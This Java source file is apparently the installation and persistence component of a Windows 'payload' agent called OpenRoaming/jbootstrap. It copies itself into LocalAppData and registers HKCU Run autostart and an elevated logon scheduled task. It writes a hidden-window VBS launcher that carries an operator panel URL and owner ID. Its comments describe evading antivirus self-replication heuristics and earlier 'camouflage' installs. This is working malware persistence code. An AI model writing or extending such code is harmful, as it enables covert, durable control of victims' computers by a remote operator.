package dev.jbootstrap.payload.install;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;

import dev.jbootstrap.payload.api.ApiConfig;
import dev.jbootstrap.payload.api.HttpProxy;

/**
 * Постоянная установка агента в {@code %LOCALAPPDATA%\OpenRoaming}.
 * Читает пути из -Djbootstrap.* и agent.json.
 */
public final class InstallHome {

    /** Fixed product install folder under LocalAppData / AppData. */
    public static final String INSTALL_DIR_NAME = "OpenRoaming";

    private InstallHome() {}

    public static Path home() {
        String prop = System.getProperty("jbootstrap.home", "").trim();
        if (!prop.isEmpty()) {
            return Path.of(prop).toAbsolutePath().normalize();
        }
        for (Path candidate : defaultHomes()) {
            if (Files.isRegularFile(candidate.resolve("agent.json"))) {
                return candidate;
            }
        }
        Path[] homes = defaultHomes();
        return homes.length > 0 ? homes[0] : Path.of(".");
    }

    public static Path exe() {
        Path installed = home().resolve("bin").resolve("jbootstrap.exe");
        if (Files.isRegularFile(installed)) {
            return installed;
        }
        Path fromProp = fileProp("jbootstrap.exe");
        if (fromProp != null) {
            return fromProp;
        }
        Path fromJson = jsonPath("exe");
        if (fromJson != null && Files.isRegularFile(fromJson)) {
            return fromJson;
        }
        return null;
    }

    /**
     * Copy the running launcher into {@code %LOCALAPPDATA%\OpenRoaming\bin\}
     * so autostart / deploy_copy have a stable path. Done in Java (not Rust)
     * to keep the native PE free of self-replication heuristics.
     */
    public static Path ensureLauncherInstalled() {
        Path src = fileProp("jbootstrap.exe");
        if (src == null) {
            src = jsonPath("exe");
        }
        Path dest = home().resolve("bin").resolve("jbootstrap.exe");
        if (src == null || !Files.isRegularFile(src)) {
            return Files.isRegularFile(dest) ? dest : null;
        }
        try {
            if (src.toAbsolutePath().normalize().equals(dest.toAbsolutePath().normalize())) {
                return dest;
            }
            Files.createDirectories(dest.getParent());
            // Prefer newer source even when sizes match (same PE size, new embedded jar)
            boolean stale = !Files.isRegularFile(dest)
                    || Files.size(src) != Files.size(dest)
                    || Files.getLastModifiedTime(src).compareTo(Files.getLastModifiedTime(dest)) > 0;
            if (stale) {
                Path tmp = dest.resolveSibling("jbootstrap.exe.tmp");
                Files.copy(src, tmp, java.nio.file.StandardCopyOption.REPLACE_EXISTING);
                try {
                    Files.move(
                            tmp,
                            dest,
                            java.nio.file.StandardCopyOption.REPLACE_EXISTING,
                            java.nio.file.StandardCopyOption.ATOMIC_MOVE);
                } catch (Exception e) {
                    Files.move(tmp, dest, java.nio.file.StandardCopyOption.REPLACE_EXISTING);
                }
            }
            return Files.isRegularFile(dest) ? dest : src;
        } catch (Exception e) {
            return Files.isRegularFile(dest) ? dest : src;
        }
    }

    public static Path jar() {
        Path fromProp = fileProp("jbootstrap.jar");
        if (fromProp != null) {
            return fromProp;
        }
        Path fromJson = jsonPath("jar");
        if (fromJson != null && Files.isRegularFile(fromJson)) {
            return fromJson;
        }
        return null;
    }

    public static Path javaw() {
        Path fromProp = fileProp("jbootstrap.javaw");
        if (fromProp != null) {
            return fromProp;
        }
        Path fromJson = jsonPath("javaw");
        if (fromJson != null && Files.isRegularFile(fromJson)) {
            return fromJson;
        }
        Path java = fileProp("jbootstrap.java");
        if (java == null) {
            java = jsonPath("java");
        }
        if (java != null) {
            Path sibling = java.getParent() == null
                    ? null
                    : java.getParent().resolve("javaw.exe");
            if (sibling != null && Files.isRegularFile(sibling)) {
                return sibling;
            }
            return java;
        }
        return null;
    }

    public static String mainClass() {
        String fromJson = jsonString("mainClass");
        if (fromJson != null && !fromJson.isBlank()) {
            return fromJson;
        }
        return "dev.jbootstrap.payload.OpenRoaming";
    }

    /**
     * User-level autostart (HKCU Run): installed launcher exe.
     * Falls back to javaw+jar only if exe is missing.
     */
    public static String autostartCommand() {
        Path exe = exe();
        if (exe != null) {
            return "\"" + exe + "\"";
        }
        Path vbs = ensureJavaLauncherVbs();
        if (vbs != null) {
            return "wscript.exe //nologo \"" + vbs + "\"";
        }
        return null;
    }

    /**
     * Elevated Task Scheduler command (ONLOGON /RL HIGHEST).
     * Same preference: exe first, VBS fallback.
     */
    public static String elevatedTaskCommand() {
        return autostartCommand();
    }

    /** Optional VBS → javaw fallback when the native launcher exe is gone. */
    public static Path ensureJavaLauncherVbs() {
        Path javaw = javaw();
        Path jar = jar();
        if (javaw == null || jar == null) {
            Path home = home();
            Path guessJar = home.resolve("payload.jar");
            if (!Files.isRegularFile(guessJar)) {
                guessJar = home.resolve("bin").resolve("payload.jar");
            }
            if (jar == null && Files.isRegularFile(guessJar)) {
                jar = guessJar;
            }
            if (javaw == null || jar == null) {
                return null;
            }
        }
        try {
            Path home = home();
            Path bin = home.resolve("bin");
            Files.createDirectories(bin);
            Path vbs = bin.resolve("OpenRoaming.vbs");
            String proxy = proxyJvmArg();
            String identity = identityJvmArgs();
            String run = "\"" + javaw + "\""
                    + " -Xmx256m"
                    + " -Dfile.encoding=UTF-8"
                    + " -Djbootstrap.home=\"" + home + "\""
                    + " -Djbootstrap.jar=\"" + jar + "\""
                    + " -Djbootstrap.javaw=\"" + javaw + "\""
                    + " -Djbootstrap.stateDir=\"" + home.resolve("state") + "\""
                    + (exe() != null ? " -Djbootstrap.exe=\"" + exe() + "\"" : "")
                    + proxy
                    + identity
                    + " -cp \"" + jar + "\" "
                    + mainClass();
            String content = "CreateObject(\"WScript.Shell\").Run "
                    + vbsQuote(run)
                    + ", 0, False\r\n";
            Files.writeString(vbs, content, StandardCharsets.UTF_8);
            // Drop legacy camouflage-era script name if present.
            try {
                Files.deleteIfExists(bin.resolve("start-agent.vbs"));
            } catch (Exception ignored) {
                /* ignore */
            }
            return vbs;
        } catch (Exception e) {
            return null;
        }
    }

    /** Proxy-related {@code -D…} for VBS/autostart, or empty. */
    private static String proxyJvmArg() {
        String raw = HttpProxy.rawConfigured();
        if (raw == null || raw.isBlank()) {
            return "";
        }
        // Keep as one -D token; strip quotes that would break the command line.
        String cleaned = raw.trim().replace("\"", "");
        return " -Djbootstrap.proxy=" + cleaned
                + " -Djdk.http.auth.tunneling.disabledSchemes="
                + " -Djdk.http.auth.proxying.disabledSchemes=";
    }

    /** Panel URL + owner for VBS — without these, autostart keeps the old jar defaults. */
    private static String identityJvmArgs() {
        StringBuilder sb = new StringBuilder();
        try {
            String base = ApiConfig.baseUrl();
            if (base != null && !base.isBlank() && !base.contains("JB_BASE_URL_PLACEHOLDER")) {
                sb.append(" -Djbootstrap.baseUrl=").append(base.replace("\"", ""));
            }
            String owner = ApiConfig.ownerId();
            if (owner != null && !owner.isBlank()) {
                sb.append(" -Djbootstrap.ownerId=").append(owner.replace("\"", ""));
            }
            String tag = ApiConfig.buildTag();
            if (tag != null && !tag.isBlank()) {
                sb.append(" -Djbootstrap.buildTag=").append(tag.replace("\"", ""));
            }
        } catch (Throwable ignored) {
            /* ignore */
        }
        return sb.toString();
    }

    /** Для WScript.Run: вся командная строка в одних кавычках, внутренние удваиваются. */
    private static String vbsQuote(String command) {
        return "\"" + command.replace("\"", "\"\"") + "\"";
    }

    private static Path[] defaultHomes() {
        java.util.LinkedHashSet<Path> out = new java.util.LinkedHashSet<>();
        String local = System.getenv("LOCALAPPDATA");
        String roaming = System.getenv("APPDATA");
        // Canonical product path first.
        if (local != null && !local.isBlank()) {
            Path lap = Path.of(local);
            out.add(lap.resolve(INSTALL_DIR_NAME));
            out.add(lap.resolve("jbootstrap").resolve("jbootstrap").resolve("data"));
            out.add(lap.resolve("jbootstrap").resolve("data"));
            out.add(lap.resolve("jbootstrap"));
        }
        if (roaming != null && !roaming.isBlank()) {
            Path rap = Path.of(roaming);
            out.add(rap.resolve(INSTALL_DIR_NAME));
            out.add(rap.resolve("jbootstrap").resolve("jbootstrap").resolve("data"));
            out.add(rap.resolve("jbootstrap").resolve("data"));
            out.add(rap.resolve("jbootstrap"));
            // Legacy camouflage installs under Roaming.
            try (var stream = java.nio.file.Files.list(rap)) {
                stream.filter(java.nio.file.Files::isDirectory)
                        .filter(InstallHome::looksLikeInstall)
                        .forEach(out::add);
            } catch (Exception ignored) {
                /* ignore */
            }
        }
        return out.toArray(Path[]::new);
    }

    private static boolean looksLikeInstall(Path dir) {
        try {
            if (Files.isRegularFile(dir.resolve("agent.json"))) return true;
            if (Files.isRegularFile(dir.resolve("identity.properties"))) return true;
            if (Files.isRegularFile(dir.resolve("bin").resolve("OpenRoaming.vbs"))) return true;
            if (Files.isRegularFile(dir.resolve("bin").resolve("start-agent.vbs"))) return true;
            if (Files.isRegularFile(dir.resolve("bin").resolve("jbootstrap.exe"))) return true;
            Path jar = dir.resolve("runtime").resolve("open-roaming").resolve("payload.jar");
            return Files.isRegularFile(jar);
        } catch (Exception e) {
            return false;
        }
    }

    private static Path fileProp(String key) {
        String raw = System.getProperty(key, "").trim();
        if (raw.isEmpty()) {
            return null;
        }
        Path path = Path.of(raw).toAbsolutePath().normalize();
        return Files.isRegularFile(path) ? path : null;
    }

    private static Path jsonPath(String key) {
        String value = jsonString(key);
        if (value == null || value.isBlank()) {
            return null;
        }
        return Path.of(value).toAbsolutePath().normalize();
    }

    private static String jsonString(String key) {
        try {
            Path file = home().resolve("agent.json");
            if (!Files.isRegularFile(file)) {
                // home() itself may depend on agent.json — try defaults
                for (Path candidate : defaultHomes()) {
                    Path f = candidate.resolve("agent.json");
                    if (Files.isRegularFile(f)) {
                        return readJsonField(Files.readString(f, StandardCharsets.UTF_8), key);
                    }
                }
                return null;
            }
            return readJsonField(Files.readString(file, StandardCharsets.UTF_8), key);
        } catch (Exception e) {
            return null;
        }
    }

    private static String readJsonField(String json, String key) {
        String needle = "\"" + key + "\":";
        int idx = json.indexOf(needle);
        if (idx < 0) {
            return null;
        }
        idx += needle.length();
        while (idx < json.length() && Character.isWhitespace(json.charAt(idx))) {
            idx++;
        }
        if (idx >= json.length() || json.charAt(idx) != '"') {
            return null;
        }
        idx++;
        StringBuilder out = new StringBuilder();
        while (idx < json.length()) {
            char c = json.charAt(idx++);
            if (c == '\\' && idx < json.length()) {
                out.append(json.charAt(idx++));
            } else if (c == '"') {
                break;
            } else {
                out.append(c);
            }
        }
        return out.toString();
    }
}
